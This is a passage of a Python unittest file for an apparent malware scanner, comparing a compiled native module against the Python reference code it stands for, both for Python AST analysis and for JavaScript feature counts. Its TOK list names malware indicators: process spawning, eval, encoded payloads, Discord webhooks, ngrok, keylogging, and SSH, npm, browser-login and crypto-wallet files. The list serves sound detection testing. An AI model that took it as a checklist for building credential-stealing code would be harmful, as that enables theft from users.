                ref = self._reference("f.py", ast.parse(src))
            except (SyntaxError, ValueError, RecursionError):
                continue
            if aegis_native.py_tree(src) is None:
                continue
            n += 1
            self.assertIsNotNone(aegis_native.py_caps(aegis_native.py_tree(src), "import"))
            self.assertEqual(self.an.analyze_tree("f.py", aegis_native.py_tree(src), "h", "", "import", []), ref)
            self.an.USE_NATIVE = False
            try:
                tree = aegis_native.py_tree(src)
                self.assertEqual(self.an.analyze_tree("f.py", tree, "h", "", "import", []), ref)
                self.assertEqual(self.an.local_names(tree.body), self.an.local_names(ast.parse(src).body))
            finally:
                self.an.USE_NATIVE = True
        self.assertGreater(n, 100)


class CompiledJsCodeFeatures(unittest.TestCase):
    """ml/js_code_features.py file_counts and size_counts by the compiled module (native/src/mljs.rs) against the
    Python code they stand for"""

    TOK = ["eval", "Function", "vm.", "runInNewContext", "Script", "compileFunction", "Buffer.from", "atob", "zlib.",
           "inflate", "inflateRaw", "Sync", "String.fromCharCode", "fromCharCode", "child_process", "exec", "execSync",
           "execFile", "spawn", "fork", "cp", "child", "childProcess", "myProcess", "process", "require", "from", "http",
           "https", "net", "dns", "fetch", "axios", ".get", "request", "resolveTxt", "new", "XMLHttpRequest",
           "WebSocket", "discord", ".com/api/webhooks", "NGROK", "keylog", "metamask", "wallet.dat", "exodus",
           "electrum", ".ssh/", ".npmrc", "Login Data", "Local State", "JSON.stringify", "process.env", "os.",
           "hostname", "_0x", "1a2b", "abcdef", "1234567", "'base64'", '"hex"', "node:", "'", '"', "(", ")", "{", "}",
           ";", ".", "$", "_", " ", "\n", "\t", "\x1c", " ", "é", "x", "function", "return", "=>", "/", "//", "/*",
           "*/", "`", "${", "=", ",", "K", "ſ", "ı", "İ"]

    @classmethod
    def setUpClass(cls):
        sys.path.insert(0, str(GUARD / "ml"))
        import js_code_features
        cls.J = js_code_features
        import aegis_native
        cls.N = aegis_native

    def test_same_counts(self):
        import random
        rnd = random.Random(5)
        texts = JS + WALK + ["".join(rnd.choice(self.TOK) for _ in range(rnd.randint(1, 120))) for _ in range(3000)]
        texts += [p.read_text(errors="replace") for p in sorted((GUARD / "rules").rglob("*.js"))]
        computed = 0
        for text in texts:
            self.assertEqual(dict(self.N.ml_js_size(text)), self.J.size_counts_py(text))
            for install_time in (False, True):
                got = self.N.ml_js_counts(text, install_time)
                if got is None:                     # declined: a letter IGNORECASE matches differently
                    self.assertTrue(any(c in text for c in "Kſıİ"), text)
                    continue
                computed += 1
                self.assertEqual(dict(got), self.J.file_counts_py(text, install_time), (install_time, text))
        self.assertGreater(computed, 1500)


if __name__ == "__main__":
    unittest.main()
